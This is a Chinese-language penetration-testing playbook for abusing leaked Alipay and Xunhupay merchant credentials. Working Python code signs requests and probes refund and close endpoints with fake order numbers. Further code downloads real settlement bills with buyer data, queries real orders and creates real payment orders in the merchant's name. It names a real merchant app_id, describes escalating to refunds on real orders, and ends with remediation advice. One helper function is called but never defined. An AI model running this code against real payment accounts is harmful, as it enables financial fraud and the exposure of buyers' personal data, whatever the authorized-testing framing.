# 支付商户凭据泄露：支付宝 RSA2 私钥 / 虎皮椒 appsecret 的权限门验证

> 用途：目标侧泄露的第三方支付商户凭据，如何在**不造成真实资金损失**的前提下，
> 证明持有者已越过“签名验证”进入订单业务层（退款/关单/查单/账单下载）。

## 0. 前置条件
- 从目标侧得到：
  - 支付宝开放平台商户应用私钥（RSA2/PKCS8）+ 对应 `app_id`（本环境实例：`2021003197612314`）
  - 虎皮椒 `appid` + `appsecret`（本环境实例：`201906163302` / `<REDACTED_XUNHUPAY_APPSECRET>`）
  - 私钥原文：`<REDACTED_RSA2_APP_PRIVATE_KEY>`
- 执行机可直连 `openapi.alipay.com`（443）、`api.xunhupay.com`（443）
- 纪律：只用**刻意不存在的订单号**探测；不提交真实订单号做退款/关单；不构造有效收款方。

## 1. 支付宝 RSA2 签名
```python
import json, base64, time
from urllib.parse import urlencode
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import padding

PRIV = open("alipay_app_private_key.pem","rb").read()
KEY  = serialization.load_pem_private_key(PRIV, password=None)

def rsa2_sign(params: dict) -> str:
    # 除 sign / sign_type 外，按 key ASCII 升序拼 a=1&b=2（值原样，biz_content 不二次编码）
    items = sorted((k, v) for k, v in params.items() if k not in ("sign", "sign_type"))
    base = "&".join(f"{k}={v}" for k, v in items)
    sig = KEY.sign(base.encode("utf-8"), padding.PKCS1v15(), hashes.SHA256())
    return base64.b64encode(sig).decode()
```
- `timestamp` 用 **GMT+8** 的 `YYYY-MM-DD HH:MM:SS`
- 公共参数：`charset=utf-8`、`sign_type=RSA2`、`version=1.0`

## 2. 权限门判据（三发闭合，均为“订单不存在”级别回执）
```python
import requests, uuid, random, string
H = "https://openapi.alipay.com/gateway.do"

def call(method, biz, signer_key=KEY):
    p = {
        "app_id": "2021003197612314",
        "method": method,
        "format": "JSON",
        "charset": "utf-8",
        "sign_type": "RSA2",
        "timestamp": "2026-11-20 12:00:00",   # GMT+8
        "version": "1.0",
        "biz_content": json.dumps(biz, separators=(",", ":")),
    }
    p["sign"] = rsa2_sign(p)      # 对照时换成随机私钥的 signer
    return requests.post(H, data=p, timeout=20).json()

fake = "NOPE" + "".join(random.choices(string.digits, k=12))
print(call("alipay.trade.refund",
           {"out_trade_no": fake, "refund_amount": "0.01"}))
# → {"code":"40004","sub_code":"ACQ.TRADE_NOT_EXIST","sub_msg":"交易不存在"}  = 签名过、进业务层

print(call("alipay.trade.close",  {"out_trade_no": fake}))
print(call("alipay.trade.query",  {"out_trade_no": fake}))
# → 同样 ACQ.TRADE_NOT_EXIST
```

三组对照：
| 对照 | 结果 | 说明 |
|---|---|---|
| 随机 RSA 私钥签名 `trade.refund` | `40002 isv.invalid-signature` | ACQ.TRADE_NOT_EXIST 不是签名层伪造 |
| 同一 app 调 `alipay.fund.trans.common.query` | `isv.insufficient-isv-permissions` | 网关能单独表达“权限不足”，退款未报 ⇒ 有权限 |
| 缺失/错误 biz_content | 参数错误（非业务码） | 排除“只校验格式” |

## 3. 只读证明：账单导出 / 真实单查单 / 下单能力
```python
# 3.1 结算账单下载（真实流水）
r = call("alipay.data.dataservice.bill.downloadurl.query",
         {"bill_type": "trade", "bill_date": "2026-11-08"})
# code=10000 + bill_download_url
url = r["alipay_data_dataservice_bill_downloadurl_query_response"]["bill_download_url"]
z = requests.get(url, timeout=30).content          # zip
# 内含 GB18030 编码 CSV：交易号/商户订单号/金额/买家掩码账号/完成时间/交易状态
# 无流水日期 → 同一 code=10000 但 sub_msg=EMPTY_DATA_WITH_BILL_FILE（空账单文件仍可下）

# 3.2 真实订单查单（只读）
call("alipay.trade.query", {"out_trade_no": "<已知真实商户单号>"})
# → code=10000，buyer_user_id / buyer_logon_id / total_amount / trade_status=TRADE_SUCCESS / send_pay_date

# 3.3 下单能力（会产生真实待支付订单，仅在授权范围内 0.01 元使用）
call("alipay.trade.precreate", {"out_trade_no": "<自造单号>", "total_amount": "0.01",
                                "subject": "qa"})
# → code=10000 + qr_code（以该商户名义真实收款）
```

## 4. 虎皮椒（MD5 签名）
```python
import hashlib, time, random, requests
APPID = "201906163302"
SECRET = "<REDACTED_XUNHUPAY_APPSECRET>"

def xh_hash(d: dict, secret=SECRET) -> str:
    s = "&".join(f"{k}={d[k]}" for k in sorted(d)) + secret
    return hashlib.md5(s.encode()).hexdigest()

def xh_post(path, trade_order_id, secret=SECRET):
    d = {"appid": APPID, "trade_order_id": trade_order_id, "reason": "qa",
         "time": int(time.time()), "nonce_str": uuid4hex()}
    d["hash"] = xh_hash(d, secret)
    return requests.post("https://api.xunhupay.com" + path, data=d, timeout=20).json()

xh_post("/payment/refund.html", "NOPE" + uuid4hex()[:8])
# → {"errcode":-1,"errmsg":"订单不存在!","data":null}         = 签名过、进业务层
xh_post("/payment/query.html",  "NOPE" + uuid4hex()[:8])
# → {"errcode":-1,"errmsg":"Order is not found!"}
xh_post("/payment/refund.html", "NOPE...", secret="0"*32)
# → {"errcode":40029,"errmsg":"错误的签名！请核对appid,appsecret。"}  = 签名层对照
```

## 5. 结论与边界
- 结论：凭据持有者可对这两家商户的**任意订单发起退款/关单**，仅受“需知道订单号”约束；
  同时可批量导出结算账单、读取真实订单、以商户名义建单。
- 边界（取证纪律）：上述退款/关单探测全部使用**不存在的订单号**，未发生任何真实退款、未改动任何订单状态；
  未提交有效订单号，故不能断言某笔真实订单可被退，但**权限门已越过**这一事实成立。
- 风险升级路径：结合账单导出（拿到真实单号）→ 可对真实订单退款/关单，存在真实资金损失。

## 6. 修复建议
- 支付宝开放平台重置该应用私钥并更换 app_secret；
- 排查清理目标侧（配置文件 / 代码仓 / 数据库 / 前端产物）中的私钥与密钥副本；
- 核对商户账单下载与退款 API 调用日志，排查异常查单/退款；
- 收紧账单下载 API 的权限申请，开启访问审计与异地/异常调用告警。
